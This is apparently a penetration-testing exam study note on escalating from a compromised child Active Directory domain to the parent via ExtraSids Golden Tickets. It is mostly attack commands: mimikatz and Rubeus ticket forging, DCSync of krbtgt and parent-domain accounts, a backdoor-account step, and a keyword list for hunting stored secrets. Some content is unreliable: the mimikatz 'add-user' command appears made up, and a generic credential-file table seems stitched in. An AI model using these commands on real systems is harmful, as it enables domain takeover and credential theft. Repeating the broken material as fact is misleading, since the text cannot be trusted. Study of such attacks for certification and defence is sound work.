```markdown
---
tags:
  - cpts
  - penetration-testing
  - ad-attacks
date: "2023-10-05"
status: complete
difficulty: advanced
---

# Child → Parent Trust Attacks

> **🎯 Objective:** Exploit SID History injection to escalate privileges from a compromised child domain to the parent domain within an Active Directory forest.

---

## 📋 Overview

**Child → Parent Trust Attacks** exploit SID History injection to escalate privileges from a compromised child domain to the parent domain within the same forest. This technique leverages the lack of SID filtering protection within forest boundaries, allowing attackers to add Enterprise Admin privileges through Golden Ticket creation with extra SIDs.

### Key Concepts:
- **SID History**: Migration scenarios - preserve access when users move between domains
- **Golden Tickets**: Kerberos tickets that provide long-term access without needing a password
- **Enterprise Admins Group**: High-level administrative group in the parent domain

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
mimikatz # lsadump::dcsync /user:<child_domain>\krbtgt
Get-DomainSID
Get-DomainGroup -Domain <parent_domain> -Identity "Enterprise Admins" | select distinguishedname,objectsid
```

### Service-Specific Enumeration

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `web.config` / `config.php` | DB connection strings |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Lack of SID Filtering Protection | Full Forest Compromise | Critical |
| Weak KRBTGT Hash Rotation Policies | Golden Ticket Creation Possible | High |

### Misconfiguration Checklist
- [ ] No SID filtering between child and parent domains
- [ ] Weak or missing KRBTGT hash rotation policies

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: ExtraSids Attack (Mimikatz)
```bash
mimikatz # kerberos::golden /user:hacker /domain:<child_domain>.<parent_domain> /sid:<child_domain_SID> /krbtgt:<KRBTGT_hash> /sids:<Enterprise_Admins_SID> /ptt
```

### Attack Vector 2: ExtraSids Attack (Rubeus)
```bash
.\Rubeus.exe golden /rc4:<KRBTGT_hash> /domain:<child_domain>.<parent_domain> /sid:<child_domain_SID> /sids:<Enterprise_Admins_SID> /user:hacker /ptt
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Verify access to parent domain controller
ls \\<parent_dc>\c$

# Perform DCSync against parent domain
mimikatz # lsadump::dcsync /user:<parent_domain>\lab_adm /domain:<parent_domain>
```

### Persistence & Lateral Movement
```bash
# Create a backdoor account in the parent domain
mimikatz # add-user /user:hacker_backdoor /password:Passw0rd! /domain:<parent_domain> /admincount:1
```

---

## 🗺️ Exam Mental Model

```text
Child Domain Compromise → KRBTGT Hash + SIDs → Golden Ticket Creation → Parent Domain Access
    (Domain Admin)        (Attack Data)       (ExtraSids Attack)     (Enterprise Admin)
```

> [!SUCCESS] Child → Parent Trust Rule of Thumb
> Exploit SID History injection to escalate privileges from a compromised child domain to the parent domain within an Active Directory forest.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Golden Ticket Creation | Monitor for long-lived Kerberos tickets | Regularly rotate KRBTGT password |
| Cross-domain access | Audit Enterprise Admin group usage | Limit child domain admin privileges |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. SID History injection can escalate privileges from a compromised child domain to the parent domain.
> 2. Golden Tickets provide long-term access without needing a password.
> 3. Regularly rotating KRBTGT passwords mitigates Golden Ticket attacks.

---

## 🔗 Related Topics

- [[Active Directory Enumeration]]
- [[Golden Ticket Attacks]]
- [[Privilege Escalation]]

---

## 🧪 Practice

- [ ] HTB Room: Active Directory
- [ ] CTF Challenge: AD Privilege Escalation
- [ ] Reproduce exploit manually without tools
```